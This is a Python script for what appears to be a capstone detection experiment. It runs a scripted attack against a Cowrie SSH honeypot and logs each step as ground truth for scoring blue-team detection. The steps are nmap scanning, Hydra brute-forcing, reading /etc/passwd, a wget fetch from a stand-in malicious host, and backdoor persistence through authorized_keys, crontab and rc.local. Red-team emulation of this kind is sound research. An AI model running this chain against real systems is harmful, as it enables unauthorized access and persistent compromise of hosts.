#!/usr/bin/env python3
"""
Capstone Phase 1 - Scripted attacker (Conditions A & B)
Runs 5 attack phases against Cowrie, writes a timestamped ground-truth log.
The log is the RED-TEAM TRUTH used to score blue-team detection.
"""
import subprocess, time, json, socket, sys, os
from datetime import datetime, timezone
import paramiko

# ---------- CONFIG ----------
TARGET = os.environ.get("VICTIM_IP", "172.20.10.5")
PORT   = int(os.environ.get("HONEYPOT_PORT", "2222"))
USERLIST = "users.txt"
PASSLIST = "pass.txt"
GT_LOG   = "ground_truth.log"      # human-readable
GT_JSON  = "ground_truth.jsonl"    # machine-readable (for metric script)
# ----------------------------

session_id = datetime.now().strftime("%Y%m%d_%H%M%S")

def log(phase, stage, action, detail=""):
    """Write one ground-truth line in both formats."""
    ts = datetime.now(timezone.utc).isoformat()
    line = f"{ts} | phase={phase} | stage={stage} | {action} | {detail}"
    print(line)
    with open(GT_LOG, "a") as f:
        f.write(line + "\n")
    with open(GT_JSON, "a") as f:
        f.write(json.dumps({
            "ts": ts, "session": session_id, "phase": phase,
            "stage": stage, "action": action, "detail": detail,
            "target": TARGET
        }) + "\n")

def phase1_recon():
    log("recon", 1, "ATTACK_START", f"target={TARGET}")
    log("recon", 1, "nmap_scan_start", f"port {PORT}")
    try:
        out = subprocess.run(
            ["nmap", "-sV", "-p", str(PORT), TARGET],
            capture_output=True, text=True, timeout=120).stdout
        found = f"{PORT}/tcp" in out and "open" in out
        log("recon", 1, "nmap_scan_done", f"ssh_open={found}")
    except Exception as e:
        log("recon", 1, "nmap_error", str(e))

def phase2_bruteforce():
    log("login", 2, "hydra_start", f"{USERLIST} x {PASSLIST}")
    creds = None
    try:
        out = subprocess.run(
            ["hydra", "-L", USERLIST, "-P", PASSLIST,
             "-s", str(PORT), f"ssh://{TARGET}", "-t", "4", "-f"],
            capture_output=True, text=True, timeout=300).stdout
        for ln in out.splitlines():
            if "login:" in ln and "password:" in ln:
                parts = ln.split()
                u = parts[parts.index("login:")+1]
                p = parts[parts.index("password:")+1]
                creds = (u, p)
                log("login", 2, "hydra_success", f"{u}/{p}")
                break
        if not creds:
            log("login", 2, "hydra_no_creds", "falling back to root/root")
            creds = ("root", "root")
    except Exception as e:
        log("login", 2, "hydra_error", str(e))
        creds = ("root", "root")
    return creds

def ssh_connect(user, pwd):
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(TARGET, port=PORT, username=user, password=pwd,
              look_for_keys=False, allow_agent=False, timeout=30)
    return c

def phase3_login(creds):
    u, p = creds
    log("login", 2, "ssh_login_attempt", f"{u}/{p}")
    try:
        c = ssh_connect(u, p)
        log("login", 2, "ssh_login_success", f"{u}/{p}")
        return c
    except Exception as e:
        log("login", 2, "ssh_login_failed", str(e))
        return None

def _shell_send(chan, cmd):
    """Send one command into an interactive Cowrie shell and read the echo/output."""
    chan.send(cmd + "\n")
    time.sleep(1.0)
    out = ""
    if chan.recv_ready():
        out = chan.recv(4096).decode(errors="ignore")
    return out[:200]

def phase4_commands(c):
    cmds = ["whoami", "id", "uname -a", "ls -la",
            "cat /etc/passwd", "ps aux", "netstat -an",
            "wget http://malicious.example/x.sh"]
    chan = c.invoke_shell()
    time.sleep(1.5)                      # let the banner/prompt settle
    if chan.recv_ready():
        chan.recv(4096)                  # flush login banner
    for cmd in cmds:
        log("command_exec", 3, "cmd_run", cmd)
        try:
            _shell_send(chan, cmd)
        except Exception as e:
            log("command_exec", 3, "cmd_error", f"{cmd} :: {e}")
        time.sleep(0.5)
    return chan                          # reuse same shell for persistence

def phase5_persistence(c, chan):
    persist = [
        "mkdir -p /root/.ssh",
        "echo 'ssh-rsa AAAAFAKEKEY attacker' >> /root/.ssh/authorized_keys",
        "(crontab -l 2>/dev/null; echo '* * * * * /tmp/backdoor.sh') | crontab -",
        "echo '/tmp/backdoor.sh' >> /etc/rc.local",
    ]
    for cmd in persist:
        log("persistence", 4, "persist_attempt", cmd)
        try:
            _shell_send(chan, cmd)
        except Exception as e:
            log("persistence", 4, "persist_error", f"{cmd} :: {e}")
        time.sleep(0.5)

def main():
    cond = sys.argv[1] if len(sys.argv) > 1 else "UNSET"
    log("meta", 0, "CONDITION", cond)   # pass A or B when running
    phase1_recon()
    creds = phase2_bruteforce()
    c = phase3_login(creds)
    if c:
        chan = phase4_commands(c)
        phase5_persistence(c, chan)
        c.close()
        log("meta", 0, "ATTACK_END", "session_closed")
    else:
        log("meta", 0, "ATTACK_END", "no_shell_access")

if __name__ == "__main__":
    main()